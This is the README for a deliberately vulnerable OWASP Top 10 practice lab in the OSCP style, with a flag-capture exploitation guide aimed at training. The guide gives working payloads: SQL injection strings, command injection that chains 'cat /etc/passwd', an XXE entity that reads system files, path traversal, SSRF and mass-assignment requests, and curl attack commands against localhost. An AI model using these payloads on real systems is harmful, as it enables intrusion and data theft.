```
# 🎯 OWASP Top 10 Penetration Testing Lab
## OSCP-Style Training Environment v2.0

A realistic, OSCP-style penetration testing lab featuring all OWASP Top 10 vulnerabilities with interactive terminal, flag capture system, and secure code comparison.

```
╔═══════════════════════════════════════════════════════════╗
║  Mission: Capture all 10 flags by exploiting OWASP Top 10║
║  Difficulty: Beginner to Intermediate                     ║
║  Time Required: 4-8 hours for complete exploitation      ║
╚═══════════════════════════════════════════════════════════╝
```

## ⚠️ CRITICAL WARNING

**THIS IS AN INTENTIONALLY VULNERABLE APPLICATION**

- 🚫 **NEVER** deploy to production
- 🚫 **NEVER** expose to public networks
- 🚫 **NEVER** use real data
- ✅ **ONLY** use in isolated environments
- ✅ **ONLY** for authorized security training

**Using these techniques against systems without authorization is ILLEGAL.**

---

## 🌟 Features

### 🖥️ Interactive Web Terminal
- Full bash/shell access via browser
- Real command execution (ls, cat, grep, curl, etc.)
- Web-based interface using xterm.js
- No SSH client needed

### 🚩 OSCP-Style Flag System
- **10 flags to capture** (just like OSCP)
- Proof-based validation
- Progress tracking
- Achievement system

### ✅ Secure Code Comparison
- **Side-by-side vulnerable vs secure code**
- Click any vulnerability to see proper implementation
- Learn how to fix each vulnerability
- Real-world remediation examples

### 📊 Progress Tracking
- Real-time flag capture status
- Completion percentage
- Report generation
- Objective checklist

### 🎯 Realistic Environment
- Multiple services
- Authentic attack vectors
- Real database with sample data
- Network simulation

---

## 🚀 Quick Start

### Method 1: Direct Installation (Recommended for Learning)

```bash
# 1. Navigate to directory
cd owasp-top10-vulnerable-app

# 2. Install dependencies
npm install

# 3. Start the enhanced version
node app-enhanced.js
```

### Method 2: Docker (Isolated Environment)

```bash
# Build the container
docker build -t owasp-lab .

# Run the container
docker run -p 3000:3000 owasp-lab
```

### Method 3: Docker Compose (Future)

```bash
docker-compose up
```

**Then open your browser:** http://localhost:3000

---

## 📋 Mission Briefing

### Your Objectives

Capture all 10 flags by exploiting these vulnerabilities:

1. ✅ **SQL Injection** - Bypass authentication
2. ✅ **Command Injection** - Execute system commands
3. ✅ **XXE (XML External Entity)** - Read sensitive files
4. ✅ **IDOR (Broken Access Control)** - Access other users' data
5. ✅ **Path Traversal** - Read files outside web root
6. ✅ **SSRF** - Access internal services
7. ✅ **Insecure Deserialization** - Privilege escalation
8. ✅ **Mass Assignment** - Modify protected fields
9. ✅ **User Flag** - Hidden in user documents
10. ✅ **Root Flag** - Requires admin access

### Available Credentials

```
Username: admin
Password: admin123

Username: john.doe
Password: Password123!

Username: jane.smith
Password: SecurePass456
```

---

## 🎮 How to Use

### 1. Start with the Terminal

The terminal tab gives you a real shell. Try these commands:

```bash
# Get help
help

# Show hints
hints

# List captured flags
flags

# Use standard commands
ls -la
cat /etc/passwd
whoami
pwd
```

### 2. Explore Vulnerabilities

Click through the **Vulnerabilities** tab to see interactive demos:

- Each vulnerability has a demo box
- Hints are provided
- Try the suggested payloads
- Watch for flags in responses

### 3. View Secure Code

Click **"✅ View Secure Code"** on any vulnerability to:

- See the vulnerable code
- See the secure implementation
- Read detailed explanations
- Learn best practices

### 4. Submit Flags

When you find a flag (format: `FLAG{...}`):

1. Go to **Flags** tab
2. Paste the flag
3. Click **Submit**
4. Watch your progress increase!

---

## 🎯 Exploitation Guide

### Flag 1: SQL Injection

**Difficulty:** ⭐ Easy

**Steps:**
1. Go to **Vulnerabilities** → **A03: Injection**
2. In the SQL Injection demo:
   - Username: `admin' OR '1'='1`
   - Password: (anything)
3. Click **Login**
4. Flag appears in response!

**What You Learned:**
- How SQL injection bypasses authentication
- Why parameterized queries are essential

**View Secure Code:** Click the button to see proper SQL handling

---

### Flag 2: Command Injection

**Difficulty:** ⭐⭐ Easy-Medium

**Steps:**
1. In **A03: Injection**, find Command Injection demo
2. In the host field, try:
   ```
   localhost; cat /etc/passwd
   ```
   or
   ```
   localhost && whoami
   ```
3. Look for the flag in the output

**Terminal Method:**
```bash
curl -X POST http://localhost:3000/api/ping \
  -H "Content-Type: application/json" \
  -d '{"host":"localhost; cat flags/command_injection.txt"}'
```

**What You Learned:**
- Command injection via unsanitized input
- How to chain commands
- Why input validation is critical

---

### Flag 3: IDOR - Access Admin Data

**Difficulty:** ⭐ Easy

**Steps:**
1. Go to **A01: Broken Access Control**
2. In IDOR demo, enter User ID: `1`
3. Click **Get User Data**
4. Admin's data (including flag) is exposed!

**Terminal Method:**
```bash
curl http://localhost:3000/api/user/1
```

**What You Learned:**
- Direct object reference vulnerabilities
- Missing authorization checks
- How to implement proper access control

---

### Flag 4: Path Traversal

**Difficulty:** ⭐⭐ Medium

**Steps:**
1. In **A01: Broken Access Control**, find Path Traversal
2. Try these filenames:
   ```
   ../flags/path_traversal.txt
   ../flags/user_flag.txt
   ../../etc/passwd
   ../app-enhanced.js
   ```

**Terminal Method:**
```bash
curl "http://localhost:3000/api/file?name=../flags/path_traversal.txt"
```

**What You Learned:**
- Directory traversal attacks
- Path validation importance
- Proper file access controls

---

### Flag 5: XXE (XML External Entity)

**Difficulty:** ⭐⭐⭐ Medium-Hard

**Steps:**
1. Go to **A03: Injection** → XXE demo
2. Replace XML with:
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<user>
  <name>&xxe;</name>
  <email>test@example.com</email>
</user>
```
3. Try reading flags:
```xml
<!ENTITY xxe SYSTEM "file:///app/flags/xxe_flag.txt">
```

**What You Learned:**
- XXE vulnerabilities
- External entity attacks
- XML parser configuration

---

### Flag 6: SSRF (Server-Side Request Forgery)

**Difficulty:** ⭐⭐ Medium

**Steps:**
1. Go to **A10: SSRF**
2. In the URL field, enter:
   ```
   http://localhost:3000/api/admin/users
   ```
3. Server fetches internal API and exposes flag

**More SSRF Targets:**
```
http://localhost:3000/api/user/1
http://127.0.0.1:3000/api/admin/users
http://localhost:3000/flags/ssrf_flag.txt
```

**What You Learned:**
- SSRF attacks
- Internal network access
- URL validation

---

### Flag 7: Deserialization

**Difficulty:** ⭐⭐ Medium

**Steps:**
1. Go to **A08: Integrity Failures**
2. In Deserialization demo, modify JSON:
```json
{"admin":true,"username":"hacker"}
```
3. Click **Deserialize**
4. You're now admin! Flag appears

**What You Learned:**
- Insecure deserialization
- Trust boundary violations
- Object validation

---

### Flag 8: Privilege Escalation (Mass Assignment)

**Difficulty:** ⭐⭐ Medium

**Steps:**
1. Still in **A08: Integrity Failures**
2. In Mass Assignment demo:
   - User ID: `2` (or your user ID)
   - Role: `admin`
   - Email: (any email)
3. Click **Update Profile**
4. You elevated your privileges!

**What You Learned:**
- Mass assignment vulnerabilities
- Property whitelisting
- Least privilege principle

---

### Flag 9: User Flag

**Difficulty:** ⭐⭐⭐ Medium-Hard

**Hints:**
- Hidden in user documents
- Need to enumerate or access documents table
- Try SQL injection to dump documents
- Or use path traversal to read files

**Steps:**
1. Use SQL injection to access documents:
```sql
' UNION SELECT id, title, content, private FROM documents--
```
2. Or use IDOR to access documents API (if exists)
3. Or read secret files via path traversal

---

### Flag 10: Root Flag

**Difficulty:** ⭐⭐⭐⭐ Hard

**Hints:**
- Requires admin privileges
- May be in admin-only documents
- Combine multiple vulnerabilities
- Think like a real penetration tester

**Approach:**
1. First gain admin access (SQL injection or privilege escalation)
2. Access admin documents
3. Use your admin session to read protected data
4. Combine IDOR + Authentication + Path Traversal

---

## 🔧 Advanced Terminal Usage

### Reconnaissance Commands

```bash
# Port scanning (if nmap available)
nmap -p- localhost

# Web scanning
curl http://localhost:3000/api/admin/users
curl http://localhost:3000/api/user/1

# File enumeration
ls -la /app
ls -la /app/flags
cat /etc/passwd

# Network
netstat -tulpn
ps aux
```

### Exploitation Commands

```bash
# Test SQL injection
curl -X POST http://localhost:3000/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin'\'' OR '\''1'\''='\''1","password":"anything"}'

# Command injection
curl -X POST http://localhost:3000/api/ping \
  -H "Content-Type: application/json" \
  -d '{"host":"localhost; cat /etc/passwd"}'

# SSRF
curl -X POST http://localhost:3000/api/fetch-url \
  -H "Content-Type: application/json" \
  -d '{"url":"http://localhost:3000/api/admin/users"}'

# Path traversal
curl "http://localhost:3000/api/file?name=../app-enhanced.js"
```

---

## 📚 Learning Resources

### After Completing This Lab

**Next Steps:**
1. ✅ Complete WALKTHROUGH.md for detailed explanations
2. ✅ Review all secure code implementations
3. ✅ Try creating your own exploits
4. ✅ Build a secure version from scratch

**Recommended Practice:**
- OWASP WebGoat: https://owasp.org/www-project-webgoat/
- PortSwigger Academy: https://portswigger.net/web-security
- Hack The Box: https://www.hackthebox.com/
- TryHackMe: https://tryhackme.com/

**OSCP Preparation:**
- PWK Course Material
- Proving Grounds Practice
- VulnHub VMs
- CTF Competitions

---

## 🛠️ Troubleshooting

### Terminal Not Working

```bash
# Check if node-pty installed correctly
npm install node-pty

# On Linux, you might need build tools:
sudo apt-get install -y make python3 g++

# On macOS:
xcode-select --install
```

### Port Already in Use

```bash
# Change port in app-enhanced.js:
# const PORT = 3001; // Change from 3000

# Or kill existing process:
lsof -ti:3000 | xargs kill -9
```

### Can't Capture Flags

- Make sure you're submitting exact flag format: `FLAG{...}`
- Flags are case-sensitive
- Check if flag was already captured (no duplicates)
- Try refreshing the page

---

## 📊 Progress Tracking

### View Your Progress

```bash
# Via API
curl http://localhost:3000/api/progress

# Check captured flags
# Go to Flags tab in web interface

# Generate report
# Click "Generate Report" button
```

### Reset Progress

```bash
# Restart the server
# Progress is stored per session (in-memory)

# To keep progress, implement persistent storage
```

---

## 🎓 What Makes This OSCP-Style?

### Similarities to OSCP Exam:

1. **Flag-Based Proof**
   - Must find and submit flags
   - Flags prove exploitation success
   - Similar to proof.txt and local.txt

2. **Multiple Attack Vectors**
   - Not just one vulnerability
   - Chain multiple exploits
   - Realistic scenarios

3. **Limited Information**
   - Must enumerate yourself
   - Hints available like exam
   - Research required

4. **Time Pressure Simulation**
   - Can set personal time limits
   - Track completion time
   - Practice efficiency

5. **Report Generation**
   - Document your findings
   - Track methodology
   - Professional practice

---

## 🔐 Security Best Practices Learned

After completing this lab, you'll understand:

### ✅ Input Validation
- Whitelist over blacklist
- Server-side validation
- Type checking

### ✅ Authentication & Authorization
- Proper password hashing (bcrypt)
- Session management
- Access control checks

### ✅ SQL Security
- Parameterized queries
- ORM usage
- Least privilege

### ✅ Command Execution
- Avoid shell execution
- Use libraries
- Strict input validation

### ✅ Data Protection
- Encryption at rest
- Encryption in transit (HTTPS)
- Sensitive data handling

---

## 📦 Project Structure

```
owasp-top10-vulnerable-app/
├── app-enhanced.js          # Main server with terminal & flags
├── app.js                   # Original vulnerable server
├── package.json             # Dependencies
├── Dockerfile              # Docker container setup
├── README-OSCP-LAB.md      # This file
├── WALKTHROUGH.md          # Detailed exploitation guide
├── public/
│   ├── index-enhanced.html # OSCP-style interface
│   ├── index.html          # Original interface
│   ├── app-enhanced.js     # Terminal & flag submission
│   ├── app.js              # Original frontend
│   ├── styles-enhanced.css # Hacker-theme styling
│   └── styles.css          # Original styles
├── files/                  # Files for path traversal
│   ├── public.txt
│   └── secret.txt
├── flags/                  # Flag files (auto-generated)
│   ├── sql_injection.txt
│   ├── command_injection.txt
│   └── ...
├── uploads/               # File upload directory
└── logs/                  # Application logs
```

---

## 🎯 Scoring Guide

### Beginner Level (< 2 hours)
- 0-3 flags: Keep practicing!
- 4-6 flags: Good start!

### Intermediate Level (2-4 hours)
- 7-8 flags: Well done!
- 9 flags: Almost there!

### Advanced Level (< 4 hours)
- 10 flags: Excellent!
- 10 flags + full report: OSCP-ready!

---

## 🤝 Contributing

Want to add more vulnerabilities or improve the lab?

1. Fork the repository
2. Create feature branch
3. Add your vulnerability
4. Include secure code example
5. Submit pull request

---

## 📄 License

MIT License - Free for educational use

---

## 🙏 Acknowledgments

- OWASP for vulnerability research
- OSCP methodology inspiration
- XTerm.js for terminal emulation
- Security community for knowledge sharing

---

## 🎖️ Completion Certificate

Once you've captured all 10 flags, you've mastered:

✅ SQL Injection
✅ Command Injection
✅ XXE Attacks
✅ IDOR Vulnerabilities
✅ Path Traversal
✅ SSRF Exploitation
✅ Deserialization Attacks
✅ Privilege Escalation
✅ Access Control Bypasses
✅ Full OWASP Top 10

**You're ready for real penetration testing challenges!**

---

## 📞 Support

- Report Issues: https://github.com/your-repo/issues
- Documentation: See WALKTHROUGH.md
- Community: Join security Discord/Slack

---

**Remember: With great power comes great responsibility. Use this knowledge ethically and legally!**

**Happy Hacking! 🎯🔐**
```
